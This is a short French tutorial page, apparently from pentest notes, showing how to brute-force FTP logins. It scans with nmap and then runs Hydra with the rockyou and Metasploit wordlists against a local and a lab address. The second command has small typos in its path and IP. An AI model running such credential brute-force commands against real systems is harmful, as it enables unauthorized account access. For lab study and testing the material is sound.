---
icon: folder-open
---

# FTP - Attaque par force brute

1. Nous lançons la commande suivante avec [Nmap ](../../reco/nmap.md)pour vérifier la version FTP et s'il présente des vulnérabilités :

```bash
nmap -sCV -p21 127.0.0.1
```

2. La version installée est la **7.93** et aucune vulnérabilité n'est détectée.

<figure><img src="../../.gitbook/assets/Pasted image 20230808192334.png" alt=""><figcaption></figcaption></figure>

2. Nous exécutons une technique de force brute en utilisant l'outil **Hydra** (si "l" ou "p" sont en minuscules, cela signifie que l'utilisateur ou le mot de passe est inconnu ; s'ils sont en majuscules, ils sont connus).

```bash
hydra -l jordan -P /usr/share/wordlists/rockyou.txt ftp://127.0.0.1 -t 15
```

4. Pwned :)

<div data-full-width="false"><figure><img src="../../.gitbook/assets/Pasted image 20230808193422.png" alt=""><figcaption></figcaption></figure></div>

**Attaque par force brute FTP**

{% code overflow="wrap" %}
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-frameword/data/wordlists/unix_passwords.txt 10.10.10.10. -t 4 ftp
```
{% endcode %}
